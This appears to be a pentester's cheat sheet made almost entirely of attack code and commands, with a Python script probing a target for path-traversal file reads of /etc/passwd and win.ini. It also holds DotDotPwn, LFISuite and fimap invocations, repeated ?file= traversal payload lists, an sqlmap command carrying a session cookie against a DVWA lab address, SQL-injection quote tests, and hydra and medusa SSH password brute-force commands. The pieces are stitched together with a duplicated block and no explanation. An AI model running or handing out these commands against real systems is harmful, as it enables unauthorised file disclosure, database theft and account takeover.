import requests

payloads = [
    "../../../etc/passwd",
    "../../../../etc/passwd",
    "../../../../../etc/passwd",
    "..\\..\\..\\windows\\win.ini",
    "..\\..\\..\\..\\windows\\win.ini"
]

for payload in payloads:
    url = f"http://target.com/vulnerable.php?file={payload}"
    response = requests.get(url)
    
    if "root:" in response.text or "[extensions]" in response.text:
        print(f"Vulnerable payload: {payload}")
        
# DotDotPwn
dotdotpwn.pl -m http -h target.com -M GET -o unix

# LFISuite
python lfisuite.py -u "http://target.com/page.php?file="

# Fimap
python fimap.py -u "http://target.com/vulnerable.php?page="
        
bash
# Test different depths
?file=../config.php
?file=../../config.php
?file=../../../config.php
?file=../../../../config.php

# Test different targets
?file=../../../etc/passwd
?file=../../../windows/win.ini
?file=../../../boot.ini


bash
# Test different depths
?file=../config.php
?file=../../config.php
?file=../../../config.php
?file=../../../../config.php

# Test different targets
?file=../../../etc/passwd
?file=../../../windows/win.ini
?file=../../../boot.ini


# Look for indicators
- File content in response
- Error messages revealing paths
- Different response times
- Different HTTP status codes

sqlmap -u "http://192.168.164.129/dvwa/vulnerabilities/sqli/?id=1&Submit=Submit#" \
--cookie="PHPSESSID=8644bc796a38f3981b904db809ac20a8; security=low" \
--dbs

UPDATE table_name 
SET property=’value’
	WHERE id = ‘’	


SELECT * FROM users 
WHERE username = 'username' AND password = 'password'

SELECT * FROM users 
WHERE username = 'username'' AND password = 'password'

SELECT * FROM users 
WHERE username = 'username"' AND password = 'password'

hydra -l debian -P /usr/share/wordlists/dirb/common.txt ssh://192.168.164.132

medusa -h 192.168.164.132 -u debian -P /usr/share/wordlists/dirb/common.txt -M ssh
